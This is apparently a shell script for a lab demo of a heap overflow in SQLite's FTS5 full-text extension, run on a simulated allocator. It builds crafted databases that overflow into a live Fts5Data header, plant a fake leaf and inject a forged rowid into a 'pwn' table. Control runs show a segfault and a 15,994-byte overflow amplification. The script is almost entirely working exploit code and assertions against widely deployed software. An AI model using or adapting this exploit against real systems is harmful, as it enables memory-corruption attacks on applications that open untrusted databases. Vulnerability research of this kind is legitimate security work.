#!/bin/sh
# End-to-end lab demo for fce5d43893 (SQLite 3.54.0 base, simulated XZone).
# Lab only (Linux x86_64). No device.
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
WORK=${WORK:-/tmp/fts5-filter}
mkdir -p "$WORK"
sh "$HERE/build.sh" >/dev/null

ADDR=0x$(nm "$WORK/sim_f" | awk '$3=="xz_fake_leaf"{print $1}')
LEAF="$WORK/fake_leaf.bin"
HDR=$(python3 "$HERE/make_fake_leaf.py" "$LEAF" --p "$ADDR" --delta 0x1122334455 --offset 14)
echo "fake leaf @ $ADDR header=$HDR"

# 1) Exploit: overflow into ty's live Fts5Data header -> fake rowid in pwn.
python3 "$HERE/gen_over.py" "$WORK/over_fake.db" --header-hex "$HDR" >/dev/null
XZ_FAKE_FILE="$LEAF" "$WORK/sim_f" run "$WORK/over_fake.db" "$WORK/out_over_fake.db" \
    > "$WORK/demo_fake.out" 2> "$WORK/demo_fake.err"
tail -1 "$WORK/demo_fake.out"
python3 - "$WORK/out_over_fake.db" <<'PY'
import sqlite3, sys
c = sqlite3.connect(sys.argv[1]); c.execute("PRAGMA writable_schema=ON")
rows = c.execute("SELECT rowid, count(*) FROM pwn GROUP BY rowid ORDER BY rowid").fetchall()
print("pwn (rowid,count):", rows)
assert (75735712598, 1) in rows, "fake rowid 75735712598 not copied into pwn"
print("OK exploit: Fts5Data overwritten, fake doclist rowid 75735712598 present in pwn")
PY

# 2) Control: zero header -> graceful EOF, no leaked rowid.
python3 "$HERE/gen_over.py" "$WORK/over_zero.db" --header-hex 00000000000000000000000000000000 >/dev/null
"$WORK/sim_f" run "$WORK/over_zero.db" "$WORK/out_over_zero.db" \
    > "$WORK/demo_zero.out" 2> "$WORK/demo_zero.err"
python3 - "$WORK/out_over_zero.db" <<'PY'
import sqlite3, sys
c = sqlite3.connect(sys.argv[1]); c.execute("PRAGMA writable_schema=ON")
rows = c.execute("SELECT rowid, count(*) FROM pwn GROUP BY rowid ORDER BY rowid").fetchall()
print("zero-header pwn:", rows)
assert not any(r[0] == 75735712598 for r in rows)
print("OK zero header: no fake rowid, VACUUM rc=0")
PY

# 3) Control: invalid pointer header -> SIGSEGV (139).
python3 "$HERE/gen_over.py" "$WORK/over_ptr.db" --header-hex 41414141414141414433221188776655 >/dev/null
set +e
"$WORK/sim_f" run "$WORK/over_ptr.db" "$WORK/out_over_ptr.db" >/dev/null 2>&1
rc=$?
set -e
echo "pointer-header control exit status: $rc (expected 139 = SIGSEGV)"
test "$rc" -eq 139

# 4) Control: without CROSS JOIN (tx outer), overflow hits a fresh free block
#    and ty's pData is never corrupted.
HDR2=$(python3 "$HERE/make_fake_leaf.py" "$LEAF" --p "$ADDR" --delta 0x1122334455 --offset 14)
python3 "$HERE/gen_over.py" "$WORK/over_nocross.db" --header-hex "$HDR2" \
    --query "SELECT y.rowid FROM ty('a*') AS y, tx('c0 : a') AS x" >/dev/null
"$WORK/sim_f" run "$WORK/over_nocross.db" "$WORK/out_over_nocross.db" \
    > "$WORK/demo_nocross.out" 2> "$WORK/demo_nocross.err"
python3 - "$WORK/out_over_nocross.db" <<'PY'
import sqlite3, sys
c = sqlite3.connect(sys.argv[1]); c.execute("PRAGMA writable_schema=ON")
rows = c.execute("SELECT rowid, count(*) FROM pwn GROUP BY rowid ORDER BY rowid").fetchall()
assert not any(r[0] == 75735712598 for r in rows), rows
print("OK no-CROSS-JOIN control: no fake rowid (overflow not at pData)")
PY

# 5) Amplification: 2000 one-byte leaf chunks -> 20,090 bytes appended to a
#    4,096-byte buffer (15,994-byte overflow), VACUUM rc=0 in the lab.
python3 "$HERE/gen_amp.py" "$WORK/amp.db" --tiny 2000
XZ_FAKE_FILE="$LEAF" NB_TRACE=1 "$WORK/sim_f" run "$WORK/amp.db" "$WORK/out_amp.db" \
    > "$WORK/demo_amp.out" 2> "$WORK/demo_amp.err"
tail -1 "$WORK/demo_amp.out"
grep -q "n=20090 nSpace=4096" "$WORK/demo_amp.err"
echo "OK amplification: pBuf.n=20090 for nSpace=4096 (overflow 15994 bytes), VACUUM rc=0"
echo "ALL OK"
